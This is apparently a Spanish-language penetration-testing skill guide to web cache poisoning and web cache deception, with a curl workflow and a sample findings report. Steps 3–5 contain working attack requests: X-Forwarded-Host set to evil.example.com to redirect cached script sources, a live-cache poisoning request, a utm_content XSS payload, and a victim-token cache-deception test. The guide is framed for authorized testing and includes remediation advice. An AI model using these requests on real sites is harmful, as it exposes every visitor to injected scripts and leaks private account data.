---
name: ataque-de-envenenamiento-de-cache-web
description: Explotación de mecanismos de caché web para servir contenido malicioso a otros usuarios
  envenenando respuestas en caché mediante encabezados y parámetros sin clave (unkeyed) durante pruebas
  de seguridad autorizadas.
domain: cybersecurity
subdomain: web-application-security
tags:
- pruebas-penetracion
- envenenamiento-cache
- seguridad-web
- cdn
- burpsuite
- owasp
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
---

# Realización de ataque de envenenamiento de caché web

## Cuándo usar

- Durante pruebas de penetración autorizadas cuando la aplicación utiliza caché de CDN o proxy inverso (Cloudflare, Akamai, Varnish, Nginx)
- Al evaluar aplicaciones web en busca de vulnerabilidades basadas en caché que puedan afectar a todos los usuarios
- Para probar si encabezados HTTP sin clave se reflejan en respuestas en caché
- Al evaluar el comportamiento de la clave de caché y vulnerabilidades de engaño de caché (cache deception)
- Durante evaluaciones de seguridad de aplicaciones con políticas de almacenamiento en caché agresivas

## Requisitos previos

- **Autorización**: Acuerdo escrito de pruebas de penetración que cubra explícitamente las pruebas de envenenamiento de caché
- **Burp Suite Professional**: Con la extensión Param Miner para el descubrimiento automatizado de encabezados sin clave
- **curl**: Para pruebas manuales de caché con control preciso de encabezados
- **Conocimiento del objetivo**: Comprensión de la capa de caché (proveedor de CDN, encabezados de caché)
- **Cache buster**: Parámetro de consulta único para aislar las solicitudes de prueba de otros usuarios
- **Precaución**: El envenenamiento de caché afecta a todos los usuarios; pruebe primero con parámetros cache-busting


> **Aviso legal:** Esta habilidad es únicamente para pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no sean de su propiedad o para los cuales no tenga permiso por escrito es ilegal y puede violar las leyes de fraude informático.

## Flujo de trabajo

### Paso 1: Identificar la capa y el comportamiento de la caché

Determine qué infraestructura de caché está en uso y cómo se construye la clave de caché.

```bash
# Check cache-related response headers
curl -s -I "https://target.example.com/" | grep -iE \
  "(cache-control|x-cache|cf-cache|age|vary|x-varnish|x-served-by|cdn|via)"

# Common cache indicators:
# X-Cache: HIT / MISS
# CF-Cache-Status: HIT / MISS / DYNAMIC (Cloudflare)
# Age: 120 (seconds since cached)
# X-Varnish: 12345 67890 (Varnish)
# Via: 1.1 varnish (Varnish/CDN proxy)

# Determine cache key by testing variations
# Cache key typically includes: Host + Path + Query string

# Test 1: Same URL, two requests - check if second is cached
curl -s -I "https://target.example.com/page?cachebuster=test1" | grep -i "x-cache"
curl -s -I "https://target.example.com/page?cachebuster=test1" | grep -i "x-cache"
# First: MISS, Second: HIT = caching is active

# Test 2: Vary header behavior
curl -s -I "https://target.example.com/" | grep -i "vary"
# Vary: Accept-Encoding means Accept-Encoding is part of cache key
```

### Paso 2: Descubrir entradas sin clave con Param Miner

Utilice Param Miner de Burp para encontrar encabezados y parámetros no incluidos en la clave de caché pero reflejados en las respuestas.

```
# In Burp Suite:
# 1. Install Param Miner from BApp Store
# 2. Right-click target request > Extensions > Param Miner > Guess headers
# 3. Param Miner will test hundreds of HTTP headers
# 4. Check results in Extender > Extensions > Param Miner > Output

# Common unkeyed headers to test manually:
# X-Forwarded-Host, X-Forwarded-Scheme, X-Forwarded-Proto
# X-Original-URL, X-Rewrite-URL
# X-Host, X-Forwarded-Server
# Origin, Referer
# X-Forwarded-For, True-Client-IP
```

```bash
# Manual testing for unkeyed header reflection
# Add cache buster to isolate testing
CB="cachebuster=$(date +%s)"

# Test X-Forwarded-Host reflection
curl -s -H "X-Forwarded-Host: evil.example.com" \
  "https://target.example.com/?$CB" | grep "evil.example.com"

# Test X-Forwarded-Scheme
curl -s -H "X-Forwarded-Scheme: nothttps" \
  "https://target.example.com/?$CB" | grep "nothttps"

# Test X-Original-URL (path override)
curl -s -H "X-Original-URL: /admin" \
  "https://target.example.com/?$CB"

# Test X-Forwarded-Proto
curl -s -H "X-Forwarded-Proto: http" \
  "https://target.example.com/?$CB" | grep "http://"
```

### Paso 3: Explotar encabezado sin clave para envenenamiento de caché

Elabore solicitudes que envenenen las respuestas en caché con contenido malicioso.

```bash
# Scenario: X-Forwarded-Host reflected in resource URLs
# Normal response includes: <script src="https://target.example.com/app.js">
# Poisoned: <script src="https://evil.example.com/app.js">

# Step 1: Confirm reflection with cache buster
curl -s -H "X-Forwarded-Host: evil.example.com" \
  "https://target.example.com/?cb=unique123" | \
  grep "evil.example.com"

# Step 2: Poison the actual cached page (WITHOUT cache buster)
# WARNING: This affects all users - only do with explicit authorization
curl -s -H "X-Forwarded-Host: evil.example.com" \
  "https://target.example.com/"

# Step 3: Verify cache is poisoned
curl -s "https://target.example.com/" | grep "evil.example.com"
# If evil.example.com appears, the cache is poisoned

# Attack with X-Forwarded-Proto for HTTP downgrade
curl -s -H "X-Forwarded-Proto: http" \
  "https://target.example.com/?cb=unique456"
# May cause cached response to include http:// links, enabling MitM

# Attack with multiple headers
curl -s \
  -H "X-Forwarded-Host: evil.example.com" \
  -H "X-Forwarded-Proto: https" \
  "https://target.example.com/?cb=unique789"
```

### Paso 4: Probar engaño de caché web (Web Cache Deception)

Engañe a la caché para que almacene respuestas autenticadas en URLs públicas.

```bash
# Web Cache Deception attack
# The cache caches based on file extension (.css, .js, .jpg)
# If the application ignores path suffixes:

# Step 1: As victim (authenticated), visit:
# https://target.example.com/account/profile/nonexistent.css
# If the application returns the profile page (ignoring .css suffix)
# AND the cache stores it because of .css extension...

# Test application path handling
curl -s -H "Authorization: Bearer $VICTIM_TOKEN" \
  "https://target.example.com/account/profile/test.css" | \
  grep -i "email\|name\|balance"

# Step 2: As attacker (unauthenticated), request:
curl -s "https://target.example.com/account/profile/test.css"
# If victim's profile data is returned, cache deception is confirmed

# Test various static extensions
for ext in css js jpg png gif ico svg woff woff2 ttf; do
  echo -n ".$ext: "
  curl -s -H "Authorization: Bearer $TOKEN" \
    -o /dev/null -w "%{http_code} %{size_download}" \
    "https://target.example.com/account/settings/x.$ext"
  echo
done

# Test path confusion patterns
# /account/settings%2f..%2fstatic/style.css
# /account/settings/..;/static/style.css
# /account/settings;.css
```

### Paso 5: Probar envenenamiento de caché basado en parámetros

Explote parámetros de consulta sin clave o diferencias en el análisis de parámetros.

```bash
# Unkeyed parameter (parameter not in cache key but reflected)
# Using UTM parameters that are often excluded from cache keys
curl -s "https://target.example.com/?utm_content=<script>alert(1)</script>&cb=$(date +%s)" | \
  grep "alert"

# Parameter cloaking via parsing differences
# Backend sees: callback=evil, Cache key ignores: callback
curl -s "https://target.example.com/jsonp?callback=alert(1)&cb=$(date +%s)"

# Fat GET request (body in GET request)
curl -s -X GET \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "param=evil_value" \
  "https://target.example.com/page?cb=$(date +%s)"

# Cache key normalization differences
# Some caches normalize query string order, some don't
curl -s "https://target.example.com/page?a=1&b=2" # Cached as key1
curl -s "https://target.example.com/page?b=2&a=1" # Same key? Or different?

# Test port-based cache poisoning
curl -s -H "Host: target.example.com:1234" \
  "https://target.example.com/?cb=$(date +%s)" | grep "1234"
```

### Paso 6: Validar el impacto y limpiar

Confirme el impacto del ataque y asegúrese de que las entradas envenenadas en caché se eliminen.

```bash
# Verify poisoned cache serves to other users
# Use a different IP/User-Agent/session to verify
curl -s -H "User-Agent: CacheVerification" \
  "https://target.example.com/" | grep "evil"

# Check cache TTL to understand exposure window
curl -s -I "https://target.example.com/" | grep -i "cache-control\|max-age\|s-maxage"
# max-age=3600 means poisoned for 1 hour

# Clean up: Force cache refresh
# Some CDNs allow purging via API
# Cloudflare: API call to purge cache
# Varnish: PURGE method
curl -s -X PURGE "https://target.example.com/"
# Or wait for TTL to expire

# Document the cache poisoning window
# Start time: when poison request was sent
# End time: start time + max-age
# Affected users: all users hitting the cached URL during the window
```

## Conceptos clave

| Concepto | Descripción |
|----------|-------------|
| **Clave de caché (Cache Key)** | Conjunto de atributos de la solicitud (host, ruta, consulta) utilizados para identificar respuestas en caché |
| **Entrada sin clave (Unkeyed Input)** | Encabezados o parámetros HTTP no incluidos en la clave de caché pero reflejados en las respuestas |
| **Envenenamiento de caché** | Inyección de contenido malicioso en respuestas en caché que se sirven a otros usuarios |
| **Engaño de caché (Cache Deception)** | Engañar a la caché para que almacene respuestas autenticadas/privadas como contenido público |
| **Encabezado Vary** | Encabezado HTTP que especifica qué encabezados de solicitud deben incluirse en la clave de caché |
| **Cache Buster** | Parámetro de consulta único utilizado para evitar afectar la caché real durante las pruebas |
| **TTL (Time to Live)** | Duración durante la cual una respuesta en caché permanece válida antes de actualizarse |

## Herramientas y sistemas

| Herramienta | Propósito |
|-------------|-----------|
| **Burp Suite Professional** | Intercepción de solicitudes y análisis del comportamiento de caché |
| **Param Miner (extensión de Burp)** | Descubrimiento automatizado de encabezados y parámetros HTTP sin clave |
| **Web Cache Vulnerability Scanner** | Herramienta automatizada de detección de envenenamiento de caché |
| **curl** | Creación manual de solicitudes HTTP con control preciso de encabezados |
| **Varnishlog** | Depuración de caché Varnish y análisis de registros |
| **Herramientas específicas de CDN** | Cloudflare Analytics, encabezados Pragma de Akamai para diagnóstico de caché |

## Escenarios comunes

### Escenario 1: Inyección de script vía X-Forwarded-Host
La aplicación refleja el encabezado `X-Forwarded-Host` en las URLs de origen de scripts. Este encabezado no forma parte de la clave de caché. Enviar una solicitud con `X-Forwarded-Host: evil.com` envenena la caché para cargar JavaScript desde el servidor del atacante para todos los visitantes posteriores.

### Escenario 2: Engaño de caché web en la página de cuenta
Una aplicación con caché en Cloudflare ignora segmentos de ruta desconocidos. Solicitar `/account/profile/logo.png` devuelve la página de la cuenta mientras Cloudflare la almacena en caché como una imagen estática. Cualquier usuario no autenticado puede acceder entonces a la página de cuenta en caché.

### Escenario 3: XSS basado en parámetros a través de caché
Los parámetros de seguimiento UTM se excluyen de la clave de caché pero se renderizan en el HTML de la página. Inyectar etiquetas `<script>` mediante el parámetro `utm_content` envenena la caché con XSS almacenado que afecta a todos los visitantes.

### Escenario 4: Envenenamiento de caché CDN mediante encabezado Host
Múltiples aplicaciones se encuentran detrás de la misma CDN. Manipular el encabezado Host provoca que la CDN almacene en caché la respuesta de una aplicación bajo la clave de caché de otra.

## Formato de salida

```
## Web Cache Poisoning Finding

**Vulnerability**: Web Cache Poisoning via Unkeyed Header
**Severity**: High (CVSS 8.6)
**Location**: X-Forwarded-Host header on all pages
**OWASP Category**: A05:2021 - Security Misconfiguration

### Cache Configuration
| Property | Value |
|----------|-------|
| CDN/Cache | Cloudflare |
| Cache-Control | max-age=3600, public |
| Unkeyed Headers | X-Forwarded-Host, X-Forwarded-Proto |
| Affected Pages | All HTML pages (/*.html) |

### Reproduction Steps
1. Send request with X-Forwarded-Host: evil.example.com
2. Response includes: <link href="https://evil.example.com/style.css">
3. This response is cached by Cloudflare for 3600 seconds
4. All subsequent visitors receive the poisoned response

### Impact
- JavaScript execution in all users' browsers (via poisoned script src)
- Credential theft, session hijacking, defacement
- Affects estimated 50,000 daily visitors during 1-hour cache window
- Can be re-poisoned continuously for persistent attack

### Recommendation
1. Include X-Forwarded-Host and similar headers in the cache key via Vary header
2. Do not reflect unkeyed headers in response content
3. Configure the cache to strip unknown headers before forwarding to origin
4. Use application-level hardcoded base URLs instead of deriving from headers
5. Implement cache key normalization to prevent key manipulation
```
